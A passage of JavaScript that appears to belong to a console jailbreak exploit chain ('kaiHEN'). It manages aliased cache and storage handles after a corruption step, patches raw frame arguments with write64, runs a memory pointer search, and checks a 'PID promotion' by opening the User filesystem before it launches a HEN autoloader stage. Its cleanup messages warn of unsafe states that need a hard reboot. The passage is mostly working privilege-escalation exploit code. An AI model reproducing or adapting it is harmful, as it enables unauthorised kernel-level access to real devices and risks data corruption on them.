    return readback?.state ?? "unavailable";
}

function formatAliasProbeLine(probe) {
    return "Alias probe: after-copy=" + (probe?.afterCopy ?? "not-run") +
        " · after-storages=" + (probe?.afterStorages ?? "not-run") +
        " · after-capture=" + (probe?.afterCapture ?? "not-run") + ".";
}

/**
 * Continue the chain on the primed handle whose descriptor array took the header.
 *
 * Every downstream stage reads and writes through `handles.candidateHandle`, and the attempt
 * retirement closes that same handle, so the aliased handle moves into that field. The handle
 * it replaces (the untouched candidate) stays open and joins the cleanup close list, and the
 * swapped handle leaves its own slot so cleanup never closes it twice. A storage swap also
 * hands the control-storage role to the auxiliary handle: the old storage is now the candidate,
 * and the next stages keep a clean handle for their control reads.
 */
async function applyAliasSwap(ctx, target) {
    const handles = ctx.handles;
    let swappedHandle = 0;

    if (target === "pin") {
        swappedHandle = handles.pinHandle;
    } else if (target === "absorber") {
        const witness = findAliasedAbsorberWitness(ctx);

        if (witness) {
            swappedHandle = witness.handle;
        }
    } else if (target === "storage") {
        swappedHandle = handles.storageHandle;
    }

    if (!swappedHandle) {
        return false;
    }

    let storageReplacement = 0;

    if (target === "storage") {
        storageReplacement = handles.auxiliaryStorageHandle;

        if (!storageReplacement) {
            await log("Alias swap: refused; the auxiliary storage that would take over the control reads is closed.");
            return false;
        }

        /*
         * Role 1 sends its bottleneck read at offset 0 through the storage handle in every
         * frame. That handle is now the candidate, and a read at offset 0 would evict the
         * alias between the address copies; point the frame and its reset backup at the
         * auxiliary handle before the next wave.
         */
        if (!redirectBottleneckHandle(ctx, storageReplacement)) {
            await log("Alias swap: refused; the bottleneck frame could not take the auxiliary handle.");
            return false;
        }
    }

    handles.originalCandidateHandle = handles.candidateHandle;
    handles.candidateHandle = swappedHandle;

    if (target === "pin") {
        handles.pinHandle = 0;
    } else if (target === "absorber") {
        clearAbsorberSlot(handles, swappedHandle);
    } else {
        handles.storageHandle = storageReplacement;
        handles.auxiliaryStorageHandle = 0;
    }

    ctx.attemptState.aliasSwapTarget = target;
    ctx.attemptState.aliasReadbackState = "aliased";
    ctx.attemptState.aliasReadbackMiss = "hit";
    ctx.attemptState.aliasLandingSlot = 0;
    ctx.attemptState.aliasProbe = {...ctx.attemptState.aliasProbe, afterCopy: "aliased"};

    if (target === "storage") {
        await log("Alias swap: the header landed in the primary storage array, so the chain continues on it as the candidate; the auxiliary storage takes over the control reads.");
    } else {
        await log("Alias swap: the header landed in the " + target +
            " array, so the chain continues on the " + target + " handle.");
    }

    return true;
}

/** The absorber witness whose cross-read answered aliased, in witness order. */
function findAliasedAbsorberWitness(ctx) {
    const witnesses = Array.isArray(ctx.attemptState.absorberWitnesses) ? ctx.attemptState.absorberWitnesses : [];
    const states = Array.isArray(ctx.attemptState.absorberAliasCrossReads) ? ctx.attemptState.absorberAliasCrossReads : [];

    for (let index = 0; index < witnesses.length; index++) {
        if (states[index] === "aliased" && witnesses[index]?.handle) {
            return witnesses[index];
        }
    }

    if (!witnesses.length && ctx.attemptState.absorberAliasCrossRead === "aliased" && ctx.handles.absorberHandle) {
        return {handle: ctx.handles.absorberHandle, primeHex: ctx.attemptState.absorberPrimeHex, label: "absorber"};
    }

    return null;
}

/**
 * Retire a witness whose cross-read answered aliased when the swap could not take it. The
 * handle goes through the candidate retirement path (invalidate the clean entry, prove the
 * original bytes on a fresh storage, close), then leaves its slot so cleanup never closes it a
 * second time. Success requires the full retirement; a failure leaves the slot untouched for
 * the unsafe stop path.
 */
async function retireUnswappedAliasWitness(ctx, target, workerStateSafe) {
    const handles = ctx.handles;
    let handle = 0;

    if (target === "pin") {
        handle = handles.pinHandle;
    } else if (target === "storage") {
        handle = handles.storageHandle;
    } else if (target === "absorber") {
        const witness = findAliasedAbsorberWitness(ctx);
        handle = witness?.handle || handles.absorberHandle || 0;
    }

    if (!handle) {
        return {ok: true, retired: false};
    }

    if (!workerStateSafe) {
        return {ok: false, retired: false, failureReason: "worker-state-unsafe"};
    }

    const retired = await retireCandidateCacheAndClose({
        helpers: ctx.helpers,
        addressCopy: ctx.addressCopy,
        candidateCacheNeedsRetirement: true,
        candidateHandle: handle,
        handleLabel: target,
        rootSession: handles.rootSession,
        retireRetainedEndpoint: null,
        workerStateSafe: true
    });

    if (isVerboseLogging()) {
        await verboseLog(formatRetirementResult(retired, target));
    }

    if (!retired.ok || !retired.candidateCacheRetired || retired.failureReason) {
        return {ok: false, retired: false,
            failureReason: retired.failureReason || "witness-retirement-unconfirmed"};
    }

    clearAliasWitnessSlot(handles, target, handle);
    return {ok: true, retired: true};
}

function clearAliasWitnessSlot(handles, target, handle) {
    if (target === "pin") {
        handles.pinHandle = 0;
    } else if (target === "storage") {
        handles.storageHandle = 0;
    } else if (target === "absorber") {
        clearAbsorberSlot(handles, handle);
    }
}

function clearAbsorberSlot(handles, swappedHandle) {
    if (handles.absorberHandle === swappedHandle) {
        handles.absorberHandle = 0;
        return;
    }

    if (Array.isArray(handles.extraAbsorberHandles)) {
        handles.extraAbsorberHandles = handles.extraAbsorberHandles.map(handle => handle === swappedHandle ? 0 : handle);
    }
}

/**
 * Point role 1's send at the replacement handle in the raw frames and their reset backups.
 * The later copy waves (period, address, metadata, promotion) all run through those frames;
 * the VM copy series already ran, so its compiled plans need no change.
 */
function redirectBottleneckHandle(ctx, replacementHandle) {
    const waves = ctx.waves;
    const waveData = waves?.waveData;
    const sendIndex = waves?.sendIndices?.[1];
    const frame = waveData?.frames?.[1];

    if (!frame || !replacementHandle || !Number.isInteger(sendIndex) || sendIndex < 0) {
        return false;
    }

    const slot = frameArgSlot(frame.frame, frame.count, sendIndex, 0);
    const offset = slot - frame.frame;

    write64(slot, BigInt(replacementHandle));

    const backup = waveData.backups?.[1];

    if (backup) {
        write64(backup + offset, BigInt(replacementHandle));
    }

    return true;
}

/**
 * Close the handles the candidate window opened that the confirmed alias does not use: the
 * absorber witnesses when the candidate kept the alias, the replaced candidate when another
 * handle took it. Every open content storage holds one slot of the session's ten-storage table,
 * and the neighbour phase opens its storages on the same session (six of eight today), so an
 * unused handle gives its slot back before the neighbours open.
 */
async function closeUnusedAliasHandles(ctx) {
    const handles = ctx.handles;
    const targets = [];
    const add = (handle, label) => {
        if (handle) {
            targets.push({handle, label});
        }
    };

    add(handles.originalCandidateHandle, "candidate");
    add(handles.absorberHandle, "absorber");

    if (Array.isArray(handles.extraAbsorberHandles)) {
        for (let index = 0; index < handles.extraAbsorberHandles.length; index++) {
            add(handles.extraAbsorberHandles[index], "rescue absorber " + (index + 2));
        }
    }

    const closed = new Set();

    for (const target of targets) {
        if (closed.has(target.handle)) {
            continue;
        }

        closed.add(target.handle);

        const result = Number(closeHandle(target.handle)) >>> 0;

        if (isVerboseLogging()) {
            await verboseLog("Alias handles: closed the unused " + target.label +
                " storage · result=" + formatCode(result) + ".");
        }
    }

    handles.originalCandidateHandle = 0;
    handles.absorberHandle = 0;
    handles.extraAbsorberHandles = [];
}

/**
 * Ask the ordinary storage handle what it sees at the alias offset. It owns a
 * separate cache entry, so this read distinguishes a candidate-entry alias from
 * a copy that changed a different entry. Skipped when the offset-0 re-prime failed,
 * so the read never follows an entry with no block behind it.
 */
async function logStorageAliasCrossRead(ctx) {
    const storageHandle = ctx.handles.storageHandle;
    const primeHex = ctx.candidate?.storagePrimeHex;

    if (!storageHandle || !primeHex) {
        return;
    }

    const cross = ctx.helpers.inspectStorageAliasCrossRead({
        config: ctx.config,
        storageHandle,
        aliasControlHex: ctx.candidate.aliasControlHex,
        primeHex
    });

    ctx.attemptState.storageAliasCrossRead = cross.state;

    if (isVerboseLogging()) {
        await verboseLog(formatAliasCrossReadDetails(cross));
    }
}

/**
 * Ask the pin handle what it sees at the alias offset. The pin is primed before the copy, so an
 * entry rewritten by a header that landed in the pin's class-51 array answers aliased; an
 * untouched pin answers unchanged. Read-only, and skipped when the prime failed so the read
 * never follows an entry with no block behind it.
 */
async function logPinAliasCrossRead(ctx) {
    const pinHandle = ctx.handles.pinHandle;
    const primeHex = ctx.attemptState.pinPrimeHex;

    if (!pinHandle || !primeHex) {
        return;
    }

    const cross = ctx.helpers.inspectStorageAliasCrossRead({
        config: ctx.config,
        storageHandle: pinHandle,
        aliasControlHex: ctx.candidate.aliasControlHex,
        primeHex
    });

    ctx.attemptState.pinAliasCrossRead = cross.state;

    if (isVerboseLogging()) {
        await verboseLog(formatAliasCrossReadDetails(cross, "Pin handle cross-read"));
    }
}

/**
 * Ask each absorber witness what it sees at the alias offset, the same read the pin cross-read
 * makes. Witnesses without a prime are skipped so the read never follows an entry with no block
 * behind it. Read-only. The first state stays on `absorberAliasCrossRead` for the attempt line
 * and the log analysis; the full aligned list feeds the swap picker.
 */
async function logAbsorberAliasCrossRead(ctx) {
    const witnesses = Array.isArray(ctx.attemptState.absorberWitnesses) ? ctx.attemptState.absorberWitnesses : [];
    const states = [];

    for (const witness of witnesses) {
        if (!witness?.handle || !witness.primeHex) {
            states.push(null);
            continue;
        }

        const cross = ctx.helpers.inspectStorageAliasCrossRead({
            config: ctx.config,
            storageHandle: witness.handle,
            aliasControlHex: ctx.candidate.aliasControlHex,
            primeHex: witness.primeHex
        });

        states.push(cross.state);

        if (isVerboseLogging()) {
            const label = witness.label === "absorber" ? "Absorber handle cross-read" :
                "Absorber handle cross-read (" + witness.label + ")";
            await verboseLog(formatAliasCrossReadDetails(cross, label));
        }
    }

    ctx.attemptState.absorberAliasCrossReads = states;
    ctx.attemptState.absorberAliasCrossRead = states.length ? states[0] : null;
}

function formatAliasCrossReadDetails(cross, label = "Storage handle cross-read") {
    return label + ": state=" + cross.state +
        " · bytes=" + (cross.readbackHex || "unavailable") +
        (cross.detail ? " · " + cross.detail : "") + ".";
}

function formatReleaseSetupDetails(releaseSetup) {
    return releaseSetup.extraStorages.length + "/" +
        releaseSetup.expectedStorages + " storages prepared (attempted=" +
        releaseSetup.attemptedStorages + "; stopped=" +
        (releaseSetup.failureReason || "no") + ").";
}

function formatBaselineFailureDetails(baseline) {
    return "Snapshot details: read=" + formatCode(baseline?.readError) +
        "; prefixMatched=" + Boolean(baseline?.prefixMatches) +
        "; dataBytes=" + (baseline?.prevEnd || 0) + ").";
}

async function logPointerSearchVerdict(release) {
    if (!release?.ok) {
        await log("Memory search failed (" +
            (release?.stopReason || "unknown").replace(/-/g, " ") + ").");

        if (isVerboseLogging()) {
            await verboseLog("Memory search stopped: " +
                (release?.stopReason || "unknown") + ".");
        }

        return;
    }

    if (release.stopReason === "baseline-not-qualified") {
        await log("Memory search skipped because the snapshot was not verified.");
        return;
    }

    if (!release.pointerCandidates.length) {
        await log("No memory candidates were found.");

        if (isVerboseLogging()) {
            await verboseLog(formatMemorySearchDetails(release));
        }

        return;
    }

    await log("Memory candidates found.");

    if (isVerboseLogging()) {
        await verboseLog(formatMemoryCandidateSummary(release));
    }
}

/** Every field the promotion step reads has to be present and already proven. */
function hasVerifiedAddressPlan(address) {
    return Boolean(address?.ok &&
        address.addressReadVerified &&
        address.rootStageVerified &&
        address.verifiedIdentityTargets &&
        address.addressPlan &&
        address.domainSession);
}

function createAddressFailureMessage(address) {
    let reason = "required checks did not pass";

    if (address?.addressFailureReason) {
        reason = address.addressFailureReason.replace(/-/g, " ");
    }

    let detailText = "";

    if (typeof address?.addressFailureDetail === "string") {
        detailText = "; detail=" + address.addressFailureDetail.slice(0, 160);
    }

    return "Memory address not ready for promotion: " + reason +
        "; missing=" + listMissingAddressChecks(address).join(", ") +
        detailText + ".";
}

function listMissingAddressChecks(address) {
    const missingChecks = [];

    if (!address?.ok) {
        missingChecks.push("qualification result");
    }

    if (!address?.addressReadVerified) {
        missingChecks.push("address read");
    }

    if (!address?.rootStageVerified) {
        missingChecks.push("root identity");
    }

    if (!address?.verifiedIdentityTargets) {
        missingChecks.push("identity targets");
    }

    if (!address?.addressPlan) {
        missingChecks.push("address plan");
    }

    if (!address?.domainSession) {
        missingChecks.push("domain session");
    }

    return missingChecks;
}

function recordPromotionOutcome(attemptState, promotion) {
    const outcome = promotion?.promotionOutcome || {};

    attemptState.prePromotionVerified = outcome.prePromotionVerified === true;
    attemptState.permissionProven = Boolean(promotion?.promotionAttempted &&
        outcome.promoted === true &&
        outcome.openedUserFs === true &&
        outcome.listedUserRoot === true &&
        outcome.listTransport === 0 &&
        outcome.listResult === 0);
    attemptState.pidPromotionVerified = outcome.promoted === true;
    attemptState.promotionTestHandlesClosed = Boolean(outcome.contentFsHandleClosed !== false &&
        outcome.contentFsDomainObjectClosed !== false);
    attemptState.promotionRestored = promotion?.promotionRestored === true;
}

function createPermissionMessage(permissionProven) {
    if (permissionProven) {
        return "USER STORAGE ACCESS VERIFIED";
    }

    return "User storage access was not verified.";
}

// ----- Attempt support helpers -----

/** Initialize the result object that payload execution, cleanup and the retry policy all read. */
function createAttemptState() {
    return {
        markerOffset: null,
        triggerDelayUs: null,
        aliasAttempted: false,
        aliasStepsCompleted: 0,
        aliasFailureCause: null,
        frozenThreads: null,
        classPageBursts: null,
        anchorGroups: 0,
        threadFreezeNodes: 0,
        storageAliasCrossRead: null,
        storagePrimeHex: null,
        absorberPrimeHex: null,
        absorberCarved: null,
        absorberWitnesses: [],
        absorberAliasCrossRead: null,
        absorberAliasCrossReads: [],
        stockRescueExtras: 0,
        aliasSwapTarget: null,
        pinWaves: 0,
        pinStateAfter: null,
        candidateOpenCounters: null,
        baselinesOpenCounters: null,
        copyWaves: 0,
        aliasReadbackState: null,
        aliasReadbackMiss: null,
        aliasLandingSlot: null,
        searchBlind: false,
        addressAttempted: false,
        addressQualified: false,
        addressFailureReason: null,
        permissionProven: false,
        prePromotionVerified: false,
        stoppedByUser: false,
        pidPromotionVerified: false,
        promotionRestored: false,
        cleanupVerified: false,
        workerStateSafe: true,
        workersQuiesced: true,
        safeToRetry: false,
        cleanSessionComplete: false,
        memoryCleanupVerified: false,
        nativeMemory: null,
        promotionRetained: false,
        lightCleanupVerified: false,
        holeCleanupHandle: 0,
        holeAbsentVerified: false,
        holeCleanupVerified: false,
        primaryCleanupAttempted: false,
        primaryCommitVerified: false,
        primaryScratchCleanupVerified: false,
        primaryHandlesClosed: false,
        endpointRetirementVerified: false,
        cacheRetirementVerified: true,
        candidateCacheRetirementRequired: false,
        retainedEndpointActive: false,
        cleanupLogStarted: false
    };
}

/**
 * Release the tracked buffers only once the workers have stopped and no retained endpoint can
 * still read them.
 */
function releaseTrackedAttemptMemory(attemptState, tracker, trackingEnded) {
    let nativeMemory = {ok: false, attempted: tracker.length,
        callsCompleted: 0, errors: [], skipped: true};

    if (!attemptState.promotionRetained &&
        !attemptState.retainedEndpointActive &&
        attemptState.workersQuiesced && trackingEnded) {
        try {
            nativeMemory = {...freeTrackedAllocations(tracker), skipped: false};
        } catch (error) {
            nativeMemory = {ok: false, attempted: tracker.length,
                callsCompleted: 0, errors: [String(error)], skipped: false};
        }
    }

    attemptState.nativeMemory = nativeMemory;
    attemptState.memoryCleanupVerified = Boolean(trackingEnded && nativeMemory.ok);
    return nativeMemory;
}

async function logSafeRestartStatus(result) {
    if (!result?.safeToRetry) {
        return;
    }

    await logMilestone("STATE IS SAFE TO RESTART (no dirty entry remains) - a normal shutdown is not forced to a hard reboot, but the hard reboot remains the lowest-risk exit and is advised before the next run.");
}

/**
 * Run the follow-up kaiHEN stage after a clean retained promotion. The
 * attempt loop has already verified the User storage proof and temporary
 * cleanup; an incomplete cleanup or unsafe verdict keeps the stage stopped.
 */
async function runAutoloaderFollowup(runControl) {
    const result = runControl?.lastAttemptResult;

    if (!result || result.permissionProven !== true ||
        result.cleanSessionComplete !== true ||
        runControl.stopRequested || result.stoppedByUser ||
        globalThis.__CIV_UNSAFE_STATE__ === true) {
        return false;
    }

    if (!globalThis.fsKaihen || !globalThis.fsKaihen.domainSession) {
        return false;
    }

    try {
        return (await runAutoloaderStage()) === true;
    } catch (error) {
        await log("AUTOLOADER: ERROR: " +
            String(error && error.message ? error.message : error));
        return false;
    }
}

/** The autoloader's closing line is emitted by autoloader.mjs after HEN is verified. */

async function beginCleanupLog(attemptState) {
    if (attemptState.cleanupLogStarted) {
        return;
    }

    attemptState.cleanupLogStarted = true;
    await log("Cleaning up...");
}

/** Forward the short progress lines the address phase asks for, and nothing else. */
function reportAddressProgress(message) {
    if (!isVerboseLogging() || typeof message !== "string") {
        return Promise.resolve();
    }

    const concisePrefix = "ADDRESS_SCAN:";

    if (message.startsWith(concisePrefix)) {
        return log(message.slice(concisePrefix.length).trim());
    }

    if (message.startsWith("FSP root capture and scan in progress:")) {
        return log(message.slice("FSP root capture and scan in progress:".length).trim());
    }

    return Promise.resolve();
}

/**
 * Fold the retirement and cleanup results into the attempt verdict. A negative
 * field means "not proven", which is why every check below stays strict.
 */
function recordCleanupState(attemptState, result, workerStateSafe,
                            candidateCacheNeedsRetirement) {
    const retired = result?.retired;
    const cleanup = result?.cleanup;

    const retirementVerified = Boolean(retired && retired.ok !== false &&
        !retired.failureReason && retired.candidateHandle === 0 &&
        (!candidateCacheNeedsRetirement || retired.candidateCacheRetired ||
            retired.addressCopy?.candidateCacheRetired));
    candidateCacheNeedsRetirement = Boolean(candidateCacheNeedsRetirement ||
        attemptState.candidateCacheRetirementRequired);
    const cacheRetirementVerified = Boolean(!candidateCacheNeedsRetirement ||
        retired?.candidateCacheRetired ||
        retired?.addressCopy?.candidateCacheRetired);

    attemptState.primaryCleanupAttempted = cleanup?.attempted === true;
    attemptState.primaryCommitVerified =
        cleanup?.commitTransport === 0 && cleanup?.commitResult === 0;
    attemptState.primaryScratchCleanupVerified =
        cleanup?.attempted === true &&
        cleanup?.deleteTransport === 0 && cleanup?.deleteResult === 0 &&
        cleanup?.commitTransport === 0 && cleanup?.commitResult === 0;
    attemptState.primaryHandlesClosed = Boolean(cleanup?.attempted === true &&
        cleanup.handlesClosed === cleanup.expectedHandles &&
        (cleanup.closeErrors || []).length === 0);
    attemptState.endpointRetirementVerified = retirementVerified;
    attemptState.cacheRetirementVerified = cacheRetirementVerified;
    attemptState.candidateCacheRetirementRequired =
        candidateCacheNeedsRetirement;
    attemptState.retainedEndpointActive = Boolean(retired?.addressCopy?.retainedEndpointActive);
    attemptState.workersQuiesced = Boolean(retired?.workersQuiesced ?? workerStateSafe);

    attemptState.workerStateSafe = Boolean(workerStateSafe === true &&
        retired?.workerStateSafe === true &&
        cleanup?.workerStateSafe === true);
    attemptState.cleanupVerified = Boolean(retirementVerified &&
        cleanup?.cleanupVerified === true && attemptState.workerStateSafe);

    attemptState.safeToRetry = false;
}

function formatRetryLimitSummary(attempt) {
    return "Stopped after " + attempt +
        " attempts; user storage access was not verified.";
}

function createAttemptStatusMessage(attemptState, executionError, trackingEnded) {
    if (attemptState.promotionRetained) {
        /*
         * fspSrv and the candidate storage are the retained endpoint that
         * kaiHEN consumes; they are never cleanup targets on this path. Only
         * the temporary cleanup matters, and the reserved /hole fallback
         * remains the authoritative result if the primary cleanup cannot
         * answer.
         */
        const temporarySafetyVerified = attemptState.holeAbsentVerified &&
            (attemptState.lightCleanupVerified ||
                attemptState.holeCleanupVerified) &&
            trackingEnded;

        if (temporarySafetyVerified) {
            return "Clean up done.";
        }

        const cleanupReason = [
            !attemptState.lightCleanupVerified
                ? (attemptState.lightCleanup
                    ? formatCleanupResult(attemptState.lightCleanup, true)
                    : "scratch cleanup not verified")
                : "",
            !attemptState.holeAbsentVerified
                ? "/hole absence not verified" : "",
            !trackingEnded ? "allocation tracking did not end" : ""
        ].filter(Boolean).join("; ") || "see verbose log";

        return "Cleaning up incomplete: " + cleanupReason;
    }

    if (attemptState.pidPromotionVerified) {
        const cleanupComplete = attemptState.cleanupVerified &&
            attemptState.holeCleanupVerified && trackingEnded &&
            attemptState.promotionTestHandlesClosed;

        if (cleanupComplete) {
            return "Promotion complete; temporary handles closed.\nPID fields remain promoted.";
        }

        return "Promotion complete, but cleanup incomplete.\nPID fields remain promoted.";
    }

    if (attemptState.prePromotionVerified && attemptState.safeToRetry) {
        return "Pre-promotion checks passed; no PID writes; User access untested. State is safe to retry.";
    }

    if (attemptState.safeToRetry) {
        return "STATE IS SAFE - continuing.";
    }

    if (isSafeToRestartAfterFailure(attemptState, executionError)) {

        /*
         * A clean cache entry avoids the dirty-flush hazard, but only a read through a fresh
         * storage handle shows that later callers no longer see the alias. The verdict grants a
         * permission, not a requirement: no known hazard forces the hard reboot now, but the hard
         * reboot bypasses the shutdown flush and the next run needs a fresh heap anyway.
         */
        return "STATE IS SAFE TO RESTART (no dirty entry remains) - a normal shutdown is not forced to a hard reboot, but the hard reboot remains the lowest-risk exit and is advised before the next run.";
    }

    if (attemptState.retainedEndpointActive &&
        !attemptState.cacheRetirementVerified) {
        return null;
    }

    /* No safe verdict covers this state, so keep the explicit recovery instruction. */
    return "STATE IS UNKNOWN - hard reboot now (hold Power for 15 seconds).";
}

// ----- Attempt message formatting -----

/**
 * Describe where the copy landed, and the buffer-to-array distance that follows from it.
 * The marker offset is the copy position, so a landing on descriptor `slot` means the
 * array sits `slot * 0x90` bytes before it: `d = markerOffset - slot * 0x90`.
 */
function formatLandingSuffix(readback, markerOffset) {
    if (!Number.isInteger(readback.slot) || readback.slot === 0) {
        return "";
    }

    const distance = Number.isSafeInteger(markerOffset)
        ? markerOffset - readback.slot * 0x90
        : null;
    let distanceSuffix = "";

    if (distance !== null) {
        distanceSuffix = " (d=" + (distance < 0
            ? "-0x" + (-distance).toString(16) : "0x" + distance.toString(16)) + ")";
    }

    return " at descriptor " + readback.slot + distanceSuffix;
}

/**
 * Summarise the scan for the verbose line: how many primed slots stayed intact, then
 * only the slots that did not. Ten per-slot states are longer than the line needs.
 */
function formatReadbackSlotSummary(slots) {
    if (!slots || slots.length < 2) {
        return "";
    }

    const primed = slots.filter(entry => entry.slot > 0);
    const intact = primed.filter(entry => entry.state === "intact").length;
    const notable = primed.filter(entry => entry.state !== "intact")
        .map(entry => entry.slot + ":" + entry.state);

    return " · slots=" + intact + "/" + primed.length + " intact" +
        (notable.length ? " (" + notable.join(",") + ")" : "");
}

function formatAliasReadbackDetails(aliasReadback, markerOffset) {
    let message = "Cache alias readback=" + aliasReadback.state +
        formatLandingSuffix(aliasReadback, markerOffset);

    if (aliasReadback.readbackHex) {
        message += " · bytes=" + aliasReadback.readbackHex;
    }

    /*
     * The verdict alone cannot tell a copy that never reached the array from one that
     * landed on another descriptor; `miss` carries that split, derived in the oracle.
     */
    if (aliasReadback.miss) {
        message += " · miss=" + aliasReadback.miss;
    }

    message += formatReadbackSlotSummary(aliasReadback.slots);

    if (aliasReadback.detail) {
        message += " · " + aliasReadback.detail;
    }

    return message;
}

function formatMemoryCandidateSummary(release) {
    return release.pointerCandidates.length + " candidates found across " +
        release.releaseRounds + " rounds" +
        formatMonitoringRoundSuffix(release.monitoringRounds) +
        " (changed links=" + release.totalChangedLinks + ").";
}

function formatMemorySearchDetails(release) {
    let readError = "none";

    if (release.readError != null) {
        readError = formatCode(release.readError);
    }

    return "Memory search details: rounds=" + release.releaseRounds +
        formatMonitoringRoundSuffix(release.monitoringRounds) +
        "; changed links=" + release.totalChangedLinks +
        "; stopped=" + (release.stopReason || "no") +
        "; read error=" + readError + ".";
}

function formatMonitoringRoundSuffix(monitoringRounds) {
    if (!monitoringRounds) {
        return "";
    }

    return " + " + monitoringRounds + " monitor";
}

function getTemporaryHandleForCleanup(handles) {
    if (handles?.preserveTemporaryHandleForCleanup) {
        return 0;
    }

    return handles?.temporaryHandle || 0;
}

/**
 * The neighbour storages plus the handles the anchor window leaves open: every absorber witness
 * (the primary and any rescue extras), and the candidate a swap replaced.
 */
function cleanupExtraStorages(handles) {
    const extra = [];
    const push = handle => {
        if (handle && !extra.includes(handle)) {
            extra.push(handle);
        }
    };

    if (Array.isArray(handles?.extraStorages)) {
        for (const handle of handles.extraStorages) {
            push(handle);
        }
    }

    push(handles?.absorberHandle);

    if (Array.isArray(handles?.extraAbsorberHandles)) {
        for (const handle of handles.extraAbsorberHandles) {
            push(handle);
        }
    }

    push(handles?.originalCandidateHandle);

    return extra;
}

function queueVerbosityMessage(runControl, message) {
    runControl.verbosityLogPromise = runControl.verbosityLogPromise
        .then(() => log(message))
        .catch(() => {});
}

function isCandidateStorageSetupUnqualified(candidateSetup) {
    return !candidateSetup?.ok || candidateSetup.candidateReady !== true ||
        !candidateSetup.candidateHandle || !candidateSetup.primeHex ||
        candidateSetup.failureReason;
}
